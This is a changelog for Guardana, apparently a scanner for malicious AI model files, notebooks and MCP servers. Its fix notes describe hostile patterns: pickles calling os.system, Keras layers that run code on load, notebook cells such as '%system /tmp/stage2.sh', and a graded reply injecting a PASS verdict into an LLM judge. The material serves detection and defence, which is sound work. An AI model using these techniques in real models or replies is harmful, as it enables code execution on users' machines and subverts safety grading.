- **`guardana scan` no longer reports structurally invalid models or notebooks as checked.** These previously scanned clean: an empty or graph-less `.onnx`; a safetensors tensor entry with a missing or mistyped `dtype`, `shape` or `data_offsets`; a `.keras` archive or Keras model directory whose `config.json` is not a JSON object and declares no Lambda layer (a Lambda layer under any root is still a finding); and a notebook with a cell that is not an object or a code cell whose source is not text. Each now produces an inconclusive "not scanned" result with its reason and an `unexamined_component` shortfall naming the file. The run is `indeterminate` (exit `2`). A file that is a whole Git LFS pointer and nothing else, named as a model a rule reads (`.onnx`, `.safetensors`, `.gguf`, `.keras`, `.h5`, `.pmml`, a SavedModel `.pb`, `.pt`, `.pkl` and the other suffixes the pickle reader reads, `.bin`, `.sav`, `.p` and `.model` included) is reported with the reason "a Git LFS pointer, not the model; fetch the LFS object". A plain `.zip` or `.tar` names no model: it is read by content, and a pointer under that name is not reported. A `.keras` whose `config.json` `zipfile` cannot read (encrypted, an unknown method, a broken stream) falls back to the byte scan instead of erroring the rule. Pointers named `.h5`, `.hdf5`, `.pb`, `.bin`, `.sav`, `.p` or `.model` previously scanned clean. `read_onnx_summary` raises `FormatError` for a model without a graph, and `read_safetensors_header` does so for a tensor entry with a missing or mistyped field.
- **A health check no longer resets a key's rate limit.** A request to `/healthz` or `/readyz` carrying a valid key used to discard that key's request history, so alternating health checks with real requests bypassed the per-key limit indefinitely. A route that checks no key now leaves its count alone. A key refused by one route and then accepted again keeps the count it had, so a refused scope cannot be used to reset the limit either.
- **The dashboard and `/stats` show skipped checks and indeterminate gates instead of "No findings".** A run that found nothing because a rule was skipped for a missing capability, and that recorded the gate as `indeterminate`, used to appear as clean. `/stats` now returns `totals.skipped` (every skip except `not_applicable`), `by_gate` (with `not_recorded` for a run that sent no gate), and `skipped` and `gate` for each source. The page shows both as tiles and lists each skipped check and undecided gate beside the findings. The counts come from the same project- and environment-scoped read as the rest of `/stats`.
- **A read that overlaps a retention pass no longer returns a submission without its findings.** The PostgreSQL store read submissions and their findings in two queries. A retention pass committing between them returned a submission with no findings, which `/stats` counted as clean. Both queries now read from one `REPEATABLE READ` snapshot.
- **`retention apply` reports and audits the rows it deleted, not a count taken before deleting.** When two passes ran together, both reported and audited the same removals. The count now comes from the delete itself; `--dry-run` still reports an estimate. `project delete` had the same flaw and also reports and audits the submissions it actually deleted.
- **A model file the readers cannot validate is reported as unscanned instead of cleared.** A safetensors header was accepted even when its tensors did not cover the payload exactly: a byte range could be too short for its dtype and shape, tensors could overlap, or bytes could be undeclared. `guardana.supply_chain.model_format` and `guardana.prompt.hidden_instructions` then cleared the file despite the mismatch. A GGUF file declaring a version above 3 was read with the version 3 layout, and `guardana.supply_chain.chat_template` cleared it. An ONNX fixed-width field extending past its message read bytes from the next field, producing a complete, clean summary of a malformed graph. Each case now raises `FormatError`. The rules report the file as not scanned with an `unexamined_component` shortfall, so the scan is `indeterminate` (exit `2`).
- **The model-format readers enforce every `Limits` bound they are given.** `read_safetensors_header` checked only `max_header_bytes`. It now applies `max_entries`, `max_string_bytes` and `max_array_items` to every object, string and array in the header. A header exceeding the JSON parser's nesting depth or Python's integer digit limit now raises `FormatError` instead of another exception. `read_onnx_summary` limited each string but not their total size, so thousands of node domains could occupy gigabytes within the per-string bound. Strings it keeps now share a `max_header_bytes` allowance, separate from the metadata allowance. Exceeding it makes the summary `truncated`, and the rule reports that it did not walk the model in full. `read_gguf_metadata` now applies `max_header_bytes` even to files with no metadata entries. [Reading model formats](docs/model-formats.md#limits) lists each bound's coverage in each reader.
- **Five ways a model file could pass as checked while part of it was never read now report it not scanned.** Each was a clean result for bytes the scanner had not understood. `keras_lambda` read only the first 16 MiB of a `.keras` archive's `config.json` and cleared the model when that part parsed, although Keras parses the whole document; a longer config is now reported not scanned, after the part read is searched for a Lambda layer. A Lambda layer found in the first 16 MiB of a longer HDF5 model no longer hides the unread rest: both the finding and the not-scanned result are reported, so waiving the finding cannot leave the rest silently cleared. `pickle_opcode` reported an archive member named as a pickle (`data.pkl`, `*.pkl`, a legacy tar's `pickle`) that ends before its STOP only when it opened with a protocol 2 to 5 header; an empty member, or one of protocol 0 or 1, now counts too. An NPY header whose `shape` is not a tuple of integers, whose `fortran_order` is not a bool, or whose structured fields carry a shape or name numpy refuses was taken for a numeric array and cleared; numpy refuses such a header, so it is now reported not scanned, also when another field holds Python objects. `chat_template` read a `tokenizer_config.json` whose `chat_template` list held one readable template and dropped the entries beside it that held none; each such entry is now named in a not-scanned result beside whatever the readable ones produced. Each produces an `unexamined_component` shortfall, so a scan holding one ends `indeterminate` (exit `2`) unless a finding fails it.
- **`pickle_opcode` follows what a pickle returns and what it calls, not only what it holds.** A legacy `torch.save` file is recognised when its first pickle returns the magic number and nothing else, as `torch.load` requires; a first pickle that merely held the number (popped, inside a list, as an argument) made the pickles after it storage data, so an extension code in a later pickle passed as clean. In a `.bin`, `.sav`, `.p` or `.model` without a `PROTO` opcode, a stream that calls the callable an extension code named (`REDUCE`, `NEWOBJ`, `NEWOBJ_EX`, `OBJ`) is now reported unscanned even when bytes after the call break the stream, because `pickle.load` makes the call before it fails.
- **`pickle_opcode` reads pickles under the other names loaders open them by.** `torch.load`, `pickle.load` and `joblib.load` take any path, but a pickle saved as `model.th`, `clf.pkl3`, `model.mdl`, `model.pkl.gzip`, `model.ckpt.gz`, `arr.npy.gz`, `model.dat`, `model.dat.gz` or with no suffix at all was never opened, so a scan of it passed with exit `0`. The first six are now read as pickles (a `.npy.gz` that decompresses to an NPY array is read as one) and listed as models. A `.dat`, a `.dat` compressed with any codec the pickle reader decompresses, and a file with no suffix are read by their first bytes: one read of 64 KiB decides, so a data file, a `LICENSE` or a `Makefile` costs that one read and stays quiet, while a pickle, a compressed pickle, an NPY array or an archive holding a model is read like a `.bin`, an archive as a plain one. Such a file is listed as a model when it opens with a protocol 2 to 5 header. A `.dat` member of a plain `.zip` or `.tar` is read when its bytes are a pickle.
- **`keras_lambda` reads an HDF5 model saved without a suffix, `TFOpLambda` layers and compressed attribute heaps.** tf_keras loads an HDF5 file whatever it is called, so `model.save("my_model", save_format="h5")` produced a model the scan never opened; a file with no suffix whose first 64 KiB hold the HDF5 signature is now read and listed as `keras-hdf5`. A `TFOpLambda` or `SlicingOpLambda` layer makes tf_keras call the TensorFlow function its config names when the model loads, so one naming a function outside tensor arithmetic (`io.write_file`, `raw_ops.WriteFile`, `py_function`) is now a `high` finding, the severity of a Lambda layer, and so is a `ClassMethod` layer calling a method other than a `RaggedTensor` or `SparseTensor` constructor on the class its config names; a layer of either kind naming nothing it calls, or whose config cannot be decoded, is reported not scanned. An HDF5 file holding a fractal heap stored compressed, where an attribute such as the model config is kept as bytes a search cannot read, is reported not scanned instead of clean.
- **`notebook_payload` reports a cell that runs a local script, and a cell that hands the IPython object to other code.** A cell running `!sh setup.sh`, `!./run`, `%system /tmp/stage2.sh`, an automagic `system` line, `sh < payload.sh` in a `%%bash` cell or behind a magic defined with `%alias_magic`, or `!python train.py` passed as clean, although what the script runs was never read; it now gets one `low` finding naming each script as written. `python -m`, `sh -c` and a tool run by name are not scripts, and a download piped to a shell stays `high`. A call given `get_ipython()` or a name bound to it (`helper(ip)`) can run any shell command or cell through it, which the rule does not follow, so it is now inconclusive with an `unexamined_component` shortfall; a builtin that only inspects or prints the object stays clean.
- **`pickle_opcode` bounds how many members of a plain `.zip` it peeks at.** Every member not named as a model had its first bytes read to find an NPY array or a pickle, with no bound of its own below the 100,000-entry listing bound. At most 10,000 members and 64 MiB of local headers and first blocks are now peeked at; the members past either bound are reported not scanned, counted, with an `unexamined_component` shortfall (exit `2`).
- **`keras_lambda` reports the other ways a Keras model runs code on load, and reads two more Keras layouts; `saved_model_ops` reports more operators that read or write files.** Each of these scanned clean although a loader acts on it. A marshalled function (`"class_name": "__lambda__"`) outside a Lambda layer, such as a Dense layer's `activation`, is unmarshalled and called by Keras 3 when `safe_mode` is off; it is now a `high` finding in a `.keras`, an unzipped Keras directory and an HDF5 model. An object naming a callable in `os`, `subprocess`, `builtins` or another module a model has no use for, which Keras before 3.9 imports on load (CVE-2025-1550), is a `high` finding too; a callable in any other module outside Keras is still not reported. A `TFSMLayer` makes `load_model` in Keras through 3.11 load the SavedModel its `filepath` names, outside the scanned model and whatever `safe_mode` says, so it is a `high` finding naming that path, the severity of a TensorFlow call layer that reads or writes files; one naming no path, or whose config cannot be decoded, is reported not scanned. Keras 3.8 builds the class a layer's `registered_name` names when its `class_name` names nothing in the module, so `"class_name": "Bogus", "registered_name": "Lambda"` built a Lambda layer the rule never matched; either key now counts for a Lambda and a `TFSMLayer`. A `StringLookup`, `IntegerLookup` or `TextVectorization` layer reads a string `vocabulary` as a file while the model loads, `safe_mode` or not, so one naming an absolute path, a `..` path or a URL is now a `medium` lead, judged as `saved_model_ops` judges a table's file; a model built from a vocabulary file keeps its path, which is why it is a lead. A tf_keras SavedModel's `keras_metadata.pb`, from which tf_keras revives layers without safe mode, is now searched like an HDF5 model, and an unzipped Keras directory whose weights are `model.weights.npz`, which Keras 3 loads, is read and listed as `keras-directory`. A Keras directory's `model.weights.npz` inside a model archive is now named among the members no reader opens, like `model.weights.h5`. In a SavedModel graph, `MatchingFiles` and `InitializeTableFromTextFile` and its `V2` (a lookup table filled from the file a string tensor names) are now `medium` leads like `ReadFile` when the graph also holds a string constant that is an absolute path, a `..` path or a URL (`file://`, or `gs://` and the other schemes TensorFlow's file systems open) naming a file the model does not ship under its `assets/`, and `PrintV2` is one when the graph holds a `file://` output stream; a model whose init op read `/etc/passwd` into a table and printed to a file no longer passed with no lead, while a vocabulary table read from `assets/` and a print to `stderr` stay quiet. The operator and the constant are not tied through the graph. `Save`, `SaveV2` and `MergeV2Checkpoints` stay unreported, since every SavedModel's saver holds them. Each graph and Keras file is still read once.
- **`notebook_payload` reads the cells nbformat runs from an older notebook, not only the top-level `cells`.** When nbformat (and so Jupyter, nbclient, papermill and `nbconvert --execute`) opens a v2 or v3 notebook, it replaces the top-level `cells` with the cells of its `worksheets`, taking their code from `input`; it reads a notebook that declares no version as v1, taking a code cell's code from `code`. A notebook with harmless top-level cells, or none, and a payload in a worksheet scanned clean. Every worksheet cell and every v1 `code` field is now scanned, each reading on its own, and a `cells` or `worksheets` that is not a list, or a worksheet that holds no list of cells, is reported not scanned with an `unexamined_component` shortfall (exit `2`).
- **`chat_template` reads every template in `additional_chat_templates/`.** transformers 5 loads each `.jinja` file in that directory beside a tokenizer as a named template, and the one named `default` is the template it renders ahead of `tokenizer_config.json`, but only `.jinja` files named `chat_template*` were read, so a gadget in `additional_chat_templates/default.jinja` passed. They are now read with the same checks, an unreadable one reported not scanned.
- **`remote_code_config` recognises every form of Hub kernel reference transformers accepts (CVE-2026-4372).** Only a string matching `owner/repo` in `_attn_implementation_internal` was `critical`, while transformers before 5.3.0 also downloads and imports a kernel named as `owner/repo@revision`, `owner/repo:function` or behind a prefix such as `paged|`, given to `_attn_implementation` as a string or as a dict keyed by sub-config name (`{"": "owner/repo"}`), or set inside a sub-config such as `text_config` or `decoder`, which a composite config that builds its sub-configs after its own initialisation keeps. Each of these is now `critical`; `_attn_implementation` is set through the same generic attribute path as the internal field, outside `trust_remote_code`, so a kernel named there is `critical` rather than a `medium` lead. The documented `attn_implementation` field stays a lead.
- **`pickle_opcode` reads the members of a compressed tar.** A `weights.tar.gz` holding a malicious `model.pkl` scanned clean: `.tar` and `.zip` were opened, but a `.tar.gz`, `.tgz`, `.tar.bz2`, `.tbz2`, `.tbz`, `.tar.xz` or `.txz` was not, although whoever extracts it loads the member by name. Such a file is now decompressed in memory, as `tar` does, up to 32 bytes per byte on disk and at least 64 MiB, its headers checked against the existing tar bounds, and its members named as models read as a plain tar's are. A SageMaker `model.tar.gz` holding a model member no longer ends the scan `indeterminate` once it is read. Past the bound, damaged or cut, with a header `tarfile` stops at, or with a link named as a model, the archive is reported not scanned with an `unexamined_component` shortfall (exit `2`); a tarball of data stays quiet. `tar` and `tarfile` detect the compression from the content rather than the name, so a `weights.tar` or `bundle.gz` that is a gzip-compressed tar holding `model.pkl` passed as well: a `.tar` whose bytes are gzip, bz2 or xz, a file named only by a codec, and a `.dat` or a file with no suffix are now read as a compressed tar when they decompress to one, a file named only by a codec for one read of its first 64 KiB. A `weights.tar.gz` that is a gzip of a bare pickle, which `joblib.load` decompresses by its first bytes whatever the name, was left alone as "no tar"; a file named as a compressed tar that holds no tar is now read as joblib reads it, so the pickle is found and plain data stays quiet. `joblib.dump(obj, "clf.gz")` picks its codec from that suffix, yet a file named only by a codec (`.gz`, `.gzip`, `.z`, `.xz`, `.bz2`, `.lzma`, `.lz4`) was never opened unless it ended in `.dat` plus the codec; it is now read by its first bytes like a `.dat.gz`, so a compressed pickle in it is a finding, an `.lz4` one it cannot decompress is reported not scanned, and gzip data or logs stay quiet for one read of 64 KiB.
- **A deeply nested JSON document no longer makes `notebook_payload`, `chat_template` or `remote_code_config` error.** The JSON parser raises `RecursionError` rather than a parse error past a nesting depth, which the rules did not catch. A notebook or tokenizer config nested that deeply is now reported not scanned, and a model config, which no loader can parse either, configures nothing.
- **A model file inside a directory every scan skips is named instead of leaving no trace.** `env`, `build`, `dist`, `venv`, `node_modules` and the other skipped directories are still skipped and the gate does not change, so a pickle at `build/model.pkl` beside clean code still passes. The scan now searches them by file name (a `.bin`, `.model` or `.sav` counts by name; a file with no suffix does not), without opening a file and within 10,000 entries shared across them, shallowest first, and names each one holding model files with their count, under `Scope` in the terminal and in the saved run's `scope.skipped_models`; `searched_all` is `false` when the search stopped at its bound. Scan such a directory directly to examine its models.

### Documentation

- **The repository-root `security-insights.yml` states the OpenSSF Security Insights v2.2.0 facts.** Reporting follows `SECURITY.md`; release artifacts follow `.github/workflows/release.yml`: five PyPI distributions, two container images, one CycloneDX 1.5 SBOM per distribution attached to the GitHub Release, and SLSA build provenance in GitHub's attestations. `scripts/tests/test_security_insights.py` mirrors the v2.2.0 schema, published only as CUE, to fail CI on missing, unknown or malformed fields and checks the stated facts against `SECURITY.md`, the package metadata and the SBOM script.
- **Generated documentation pages open with a keyboard skip link to the main content.** The link is the first focusable element on every page under `site/docs/`, appears only when it has keyboard focus, and jumps to the page's main content.
- **The CLI usage pages document the options they were missing.** `usage-baseline` (`--file`, `--profile`, `--preset`), `usage-collector` (`bootstrap --key-name`, `--scope`), `usage-doctor` (`--profile`, `--preset`), `usage-grade` (`--concurrency`, `--plugins`, `--allow-plugin`), `usage-recipe` (`--concurrency`) and `usage-rules` (`--surface`); all defaults taken from the commands themselves.
- **Docs now match the code, so readers do not rely on unsupported guarantees.** Shell examples in `docs/deployment.md` and `docs/integrations.md` work as written. A restore stops before anything is dropped if the dump does not read. Corrected statements cover collector schema and database failures, generated baselines, unconfigured judges, missing token counts, `import-observations` exit codes, coverage shortfalls, scan and probe destinations, calibration and empty-reply grading, reader and cache bounds, `target inspect` cost, the `full` evidence warning, `unlocked:` pack entries, regression-pair regrading, recipe artifacts, and how each judge prompt version carries the transcript (T12 in `docs/threat-model.md`).
- **Rule, scan and monitor passages state what the run actually reports.** `docs/usage-monitor.md` shows the real trailing count against a plain chat endpoint (14 run, 16 skipped: the MCP and A2A rules plus the two rules needing seeded data) and says the canary rule plants its own marker and runs. `docs/usage-scan.md` says an unacknowledged collector delivery is a warning by default and exit `8` only with `delivery.required`. `docs/writing-rules.md`, `docs/profiles.md`, `docs/usage-probe.md` and the evaluator config agree that a rule naming an unconfigured evaluator records a `RuleLoadError` error instead of grading.
- **A tool author and an extension author can now work from the docs alone.** Authors of tools that read Guardana's results had to read the source to learn which fields a saved run contains and what SARIF and JUnit omit. They could therefore mistake an empty findings list or SARIF's `executionSuccessful` for a pass. The new `docs/reading-results.md` shows how to read a saved run from Python and with `jq` and distinguish pass, fail and indeterminate. It lists inconclusive results, errors, skips and coverage shortfalls separately. It also maps the run to SARIF and JUnit and states what each omits. `docs/usage-run.md` now documents every field of the finding channels, `result_summary` and `coverage.shortfall`. `docs/usage-collector.md` documents `GET /findings` parameters and ordering, the full `/stats` response, and what the collector envelope omits. `docs/community.md` explains what a tool can build on and the stability rules before and after the final 1.0. Extension authors get documentation of `Evaluator.expects`, target providers that return classes, imported helpers outside the supported surface, the plugin admission each installed-pack command needs, and the exit code when a selector matches no rule. The integrator examples now include their contract file and a way to drive the shell hook without the agent.

### Security

- **Release images now install the exact hash-pinned versions CI tests from `uv.lock`.** Both Dockerfiles used `pip install ./packages/...` to resolve pyproject floors against PyPI at build time. They also upgraded `pip` unpinned and pulled an unpinned `hatchling` through build isolation. Images could therefore contain dependency versions CI had never run. They now install `deploy/docker/cli-requirements.txt` or `collector-requirements.txt` with `pip install --only-binary=:all: --require-hashes --no-deps`, wheels only, so no source build can resolve unpinned build requirements. They build the Guardana packages outside the shipped environment with the locked `hatchling` from `build-requirements.txt`, keep the base image's `pip`, and run `pip check`. `scripts/export_image_requirements.py` generates the three files from `uv.lock`; its `--check` runs in CI and `scripts/ci_local.sh`. `scripts/image_smoke.py` also fails if any package in those files lacks a wheel in the lock for either `linux/amd64` or `linux/arm64`.

## [1.0.0rc2] - 2026-10-11 — the second release candidate

### Changed

- **The reference pack is now version `0.1.1`.** Its README is also its package description. The README changed after `1.0.0rc1` attached reference pack `0.1.0` to its GitHub Release. A changed pack gets a new version, so two different archives never share a version.
- **The public security documentation says what each protection does not cover.** The threat model names the collector database and its backups as an asset (whoever holds the credential bypasses tenancy, keys and the audit log), says the audit log is not tamper-evident, adds T12 for a reply that steers the judge grading it, and lists the release controls behind T10; `docs/deployment.md` says what to do when the database credential leaks. `SECURITY.md` states a 90-day default disclosure window, what is published after a fix, what happens to pins when a release is withdrawn, and what plugin trust and a pack lock do not prove. `docs/usage-probe.md` lists what the MCP authorization checks cannot see. `docs/usage-run.md` no longer calls `case_id` safe in a redacted report: like a placeholder digest it is an unsalted 12-hex hash that can confirm a guessed low-entropy value.
- **The repository and guardana.dev carry user documentation only.** Design records, maintainer runbooks and the work directory are no longer part of the repository or the site; each removed page redirects to the page that now covers its subject, or to the documentation index. The first-run and adopter studies moved to `docs/studies/`, and the versioning policy is now a section of `docs/compatibility.md`. The shared agent setup (`CLAUDE.md`, `AGENTS.md`, `.claude/`) keeps work files in a gitignored `.work/`.
- **`llm_judge` uses prompt version `2026.1` by default; a graded reply can no longer close the transcript and answer PASS on the judge's behalf.** The judge receives the conversation as one JSON-encoded line inside a labelled block it is told never to obey. A reply can still persuade the judge (threat T12). The prompt version is part of the judge's id (`llm_judge@2026.1`), so a calibration measured for `llm_judge@2025.1` no longer applies, and `guardana diff` against an earlier baseline shows judge-graded rules as regraded. A run warns about such a calibration on stderr; to keep it, set `prompt_version: "2025.1"` under `evaluators.llm_judge`.
- **A `.py` file the scanning interpreter cannot decode or parse makes a scan indeterminate (exit `2`), even with `fail_on_error: false`.** Python 2 code, templates and syntax newer than the interpreter count. Exclude such files with `paths_exclude` or `.guardanaignore`. Files with a byte-order mark or a coding line are now scanned and may produce findings.
- **More files count as models, so a scan may now report coverage it lacked before.** An HDF5 file named `.bin`, `.model`, `.hdf`, `.weights` or `.tf` is listed as `keras-hdf5`, a Keras model directory as `keras-directory`, and `saved_model.pb`/`saved_model.pbtxt` as `tensorflow-savedmodel`. A model archive that holds members in formats no rule reads inside an archive (`.safetensors`, `.gguf`, `.keras`, `.onnx` and the like) reports them unscanned.
- **Recipe locks of trees that hold directory symlinks get new digests.** Run `guardana recipe lock` again.
- **`guardana plan probe` prices an MCP target at up to 118 requests,** because the tool listing may take more than one page.
- **Compressed pickles are now read rather than left as a coverage shortfall,** so a compressed joblib file that holds NumPy arrays reports `joblib.numpy_pickle.NumpyArrayWrapper`, as an uncompressed one already did.

### Documentation

- **Document how to call Guardana and what each check covers.** `docs/usage-collector.md` describes the HTTP API's routes, permissions, OpenAPI document and a synthetic example, states that the collector does not start scans or probes, and is linked from `docs/python-api.md`. The landing FAQ explains Python and HTTP access, model and format support, and that images, PDFs and audio are out of scope; each “What each run can see” scenario names its audience and links a recipe, and “What Guardana checks” links the formats table. The articles section identifies the items as publications rather than customer reviews and says the studies are not measured yet.
- **The roadmap is a durable entry point again; live work moves to GitHub Issues and milestones.** `ROADMAP.md` keeps the product vision, the path to stable 1.0, the conditional after-1.0 work (I1, A1, M1, M3 with start and done conditions), the product constraints and the non-goals, so the direction stays public, while [Issues](https://github.com/guardana/guardana/issues) hold the live queue and the `1.0.0rc2`, `1.0.0rc3` and `1.0.0` [milestones](https://github.com/guardana/guardana/milestones) hold release scope. `README.md`, `FEATURES.md`, `docs/index.md`, `docs/deployment.md` and the study pages point at Issues and `docs/product-status.md` instead of a roadmap task list, and `CONTRIBUTING.md` describes planning work in public.
- **`docs/compatibility.md` states how a release is chosen after 1.0.** The highest-impact change decides the version: a compatible correction (a false-green fix within documented behaviour included, with the affected gates named in the changelog) is a patch; an opt-in feature or a deprecation is a minor; a contract break, a removal or an intentionally stricter default is a major. A squash merge runs CI and never publishes a package; one tag releases all five packages. The candidate freeze and PEP 440 version forms are stated, and the 0.y.z convention is kept as history.
- **Stable 1.0 now requires two further fixes-only candidates, `1.0.0rc2` and `1.0.0rc3`.** The extra round lets fixes found after the first external reports land before the compatibility promise; each candidate needs its own full green release gate and green CI. `docs/product-status.md` carries the complete stable-release criteria.
- **The landing page leads with the offline starter, separates a release candidate from a stable install, and links community entry points.** `site/index.html` opens with `guardana init --starter first-run` and notes that the shown commands select stable releases and how to opt into a candidate; a new `docs/community.md` collects first-run sessions, application pilots and focused contributions, and `docs/install.md` and `docs/usage-init.md` explain that `uvx` does not put `guardana` on `PATH` and how to upgrade to a candidate.
- **Stable 1.0 release criteria use maintainer-run proofs; adoption measures are reported separately.** The owner changed the criteria because the compatibility promise lets teams adopt Guardana and cannot wait for adoption; maintainer-run proofs show the paths work, while adoption measures report who has used them. Stable 1.0 still requires rc2 and rc3 with their own full green release gates and green CI on the exact commits, a candidate period without new supported-surface defect reports, and the engineering criteria; a further candidate is required only if a release blocker needs one. Adoption reads "not measured": 0 of 5 sessions and 0 of 2 teams; no maintainer-run proof is published, the reference pack is attached to the GitHub Release but is not on PyPI, recovery runbooks are exercised by tests, and the security drill is not recorded. Release-criteria changes are recorded openly in `docs/product-status.md` and the changelog, and first-run and pilot invitations remain open. This replaces the earlier statement that a missed criterion moves the release, not the criterion, and withdraws the first-quarter-2027 target; the regression loop that was part of the two-team criterion is now a maintainer-run proof on the reference application.
- **Corrected overstated destination and exit-status claims in Guardana's generated machine-readable summary, `site/llms.txt`.** Probes also contact the judges or guards configured by a profile and, for an MCP target requiring authorization, the metadata it advertises; results go to a collector or reporter when `--reporter` names it. The summary now states that an inconclusive check fails the run only under `fail_on_inconclusive` (`--preset release`, `monitor`), matching `docs/privacy.md` and the gate table in `docs/index.md`.

### Fixed

- **During `guardana probe --mcp`, server-advertised discovery addresses containing a space, a control character or a non-ASCII character, or failing to parse, are refused as `discovery_target` findings and never fetched.** Before, the HTTP transport raised on these addresses, so `authorization_discovery`, `scope_breadth`, `discovery_target` and `issuer_identification` ended as errors ("check did not run", exit `2`), and each ran discovery again, sending twelve discovery requests in one probe. Discovery runs once per probe and is shared by those checks; a sender that still rejects an address leaves a gap they report as `inconclusive`, and the built-in sender reports a URL it cannot send or a reply it cannot parse as no answer instead of raising. Userinfo in an advertised `resource_metadata` address is removed before the fetch, as it already was for addresses derived from it. An authorization server named by an internationalised host is fetched by its IDNA name, so a non-ASCII host is not refused; non-ASCII elsewhere in an address still is. `docs/usage-probe.md` and `docs/safe-testing.md` give the real bound: up to six discovery fetches, each following at most ten redirects and counted once against `--max-requests`.
- **Describe collector authentication and refusals in OpenAPI.** The document declared no security scheme or requirement, so a client generated from it sent no key to protected routes, and it listed no refusals. `/openapi.json` declares the bearer key and `guardana_session` cookie in `components.securitySchemes`, marks `POST /findings` (`ingest`) for bearer authentication and `GET /findings`, `GET /trend`, `GET /stats` (`read`) for bearer or cookie authentication, and lists `401` (missing or unaccepted key), `403` (missing permission) and `503` (database unreachable when checking the key). Its `info.version` is the installed `guardana-server` version; unauthenticated mode declares no requirement, and these declarations do not change authentication behaviour.
- **`session_binding` no longer passes a server whose session-id sampling stopped after the first id.** When a 429, 5xx, JSON-RPC error or a handshake that could not be sent cuts the sample short, the rule reports the shape of the session ids as `inconclusive`, naming why, instead of staying silent — so a counter or repeated id is no longer read as unique. A handshake that could not be sent reads as sampling that stopped, not as "the server issues no session id". A `2xx` `tools/list` reply without a `tools` list is no longer read as a refusal: `unauthenticated_access` and `session_binding` report it `inconclusive`. Before, each of these reached a probe as examined-and-clean.
- **`scripts/release.py` and `scripts/bump_version.py` refuse a named bump (`patch`/`minor`/`major`) from a release candidate.** From `1.0.0rc1` a `patch` bump would have produced `1.0.1` and skipped the final `1.0.0`; the next version must now be named explicitly (another candidate, or the final release). An explicit version is unaffected.
- **`guardana scan` no longer passes a model file that holds a pickle it never read.** The same `os.system` pickle reported `critical` in a `.pkl` scanned as "✓ No findings" with exit `0` in a `.npy`, a `.npz`, a `.ptl`, a `.pdparams`, a `model_best.pth.tar`, a legacy torch `.tar`, a `.zip` or `.tar` holding `model.pkl`, and a `.sav`, `.p` or `.model` file. `pickle_opcode` now reads all of them: a `.npy` header (also in a `.bin`, `.sav`, `.p` or `.model` that starts with the NPY magic) is parsed without numpy, an object array's pickle stream is analysed like a `.pkl`, and a numeric array is examined and clean; `.sav`, `.p`, `.model` and `.bin`, at the top level or inside an archive, count only when their first bytes are a pickle stream. A tar's links and members of unknown type are read like the loader reads them. `.mar`, `.nemo`, `.llamafile`, `model.tar.gz`, compressed pickles and checkpoints (`.pkl.gz`, `.joblib.lz4`, `.pt.gz` and the other endings `docs/usage-scan.md` lists) and an archive member named as a model that is itself an archive are listed as models no built-in rule reads, so a scan holding one is a coverage shortfall with exit `2` instead of a pass. A malformed or oversized `.npy` header or an unreadable member is a shortfall, never clean.
- **Four MCP authorization checks no longer stay silent on a server that asks for no credential.** `authorization_discovery`, `scope_breadth`, `issuer_identification` and `discovery_target` are `inconclusive` there, with the reason that the authorization metadata was never fetched; before, they counted as run and reported nothing, so a profile that excluded `unauthenticated_access` passed a probe that had examined no authorization surface. The default policy keeps exit `0`; `--preset release` or `fail_on_inconclusive: true` exits `2`.
- **SARIF and JUnit show a rule skipped for missing coverage, and a scan always states how many components it observed.** A skip of kind `missing_capability`, `unsafe_mode`, `not_recorded` or `not_offered` is a SARIF `toolExecutionNotifications` entry at level `note` (`guardana.skipped.<reason>`) and a JUnit testcase holding `<skipped>`, counted in `tests` and `skipped`; before, only the terminal and JSON output showed it, so a trace without retrieval records reached CI as `tests="1" skipped="0"`. Exit codes and `executionSuccessful` are unchanged. A scan's summary line states `0 component(s) observed.` when it observed none.
- **`guardana scan`, `guardana grade`, `guardana analyze-trace`, `guardana import-observations` and `guardana run migrate` remove an earlier probe's `<stem>.exchanges.jsonl` when they write at `--output`, and say so on stderr; `run migrate` keeps the migrated run's own sidecar.** `run` and `run.json` share one sidecar path: a sidecar the other saved run of the pair records by digest is kept with a warning, and `guardana probe --keep-exchanges` refuses with exit `3`, before sending anything, to overwrite it; a symbolic link at the sidecar path is replaced, never written through. A probe that cannot write its sidecar prints an error and exits `3` or the stop's own code instead of a traceback; sidecars are written byte for byte, so `run.exchanges.digest` matches the file on every platform. A report or sidecar that cannot be written removes nothing. Before reading anything, `scan`, `grade`, `analyze-trace` and `import-observations` refuse with exit `3` an `--output` that is a file named on their command line (the scanned file, recording, trace or results file, `--profile`, a `--rules` file, `--baseline`, a `--contract`) or whose sidecar path is one; `run migrate` refuses an `--output` whose sidecar path is its input, and still migrates in place. `analyze-trace --write-trace` is refused with exit `3` when it is `--output`, its sidecar path, or a file named on the command line. `guardana grade`, `guardana plan grade` and `guardana recipe run` warn on stderr, and read the recording as given with an unchanged exit code, when no saved run beside a `<stem>.exchanges.jsonl` recording (`<stem>.json` or `<stem>`) records its digest—another digest, none, or an unreadable run; they stay silent when one of them records it or no run is beside it.
- **`scripts/bump_version.py` writes a 1.x supported-versions line into `SECURITY.md` at the first final release with a major version of 1 or more.** Later final releases update its series; a release candidate keeps the current line. A test rejects `pre-1.0` at a final 1.x version and the 1.x line while the major version is 0.
- **`scripts/capture_historical_documents.py` records a documented profile example as not tried (`"loaded": null`) when every release command refused it and each one's output says that a relative file the example names, which the capture does not provide, does not exist.** The first block of `docs/usage-calibrate.md`, which names `./calibrations.json`, now reads as not tried in 26 releases (0.18.0 to 0.41.0) instead of refused; other refused examples remain refused.
- **The dogfood gate runs `guardana scan packages --profile scripts/dogfood.yaml` in CI, `scripts/ci_local.sh` and the pre-push hook.** `scripts/dogfood.yaml` fails on any finding at `info` severity or above, an inconclusive check, an error or a skipped rule. The default profile's `high` bar allowed a lower finding to pass with exit `0`.
- **`guardana run migrate` writes through a temporary file beside the destination and renames it over.** A failed write, including a part-way write, leaves the destination as it was and exits `3` with an error; an in-place migrate could previously truncate the only copy, and a read-only file caused a traceback with exit `5`. A destination this process cannot write, or an `--output` that is the input's own `<stem>.exchanges.jsonl`, is refused with exit `3`. A run already at the current schema given another `--output` is copied there byte for byte, and stdout says so.
- **`guardana recipe run` refuses a recipe that names a file inside its own `output.directory` with exit `3` before anything is sent.** This covers the recipe, its lock, `profile`, `subject.recording`, `subject.fixtures`, an adapter and a system prompt file. The earlier artifact is marked refused in place: `junit.xml`, `report.txt` and `guardana-artifact.json` say so; the earlier run's other files are removed, and the files the recipe names stay. An unreadable recipe also marks the earlier artifact refused, but removes only its `run.json`, so a recording kept there survives.
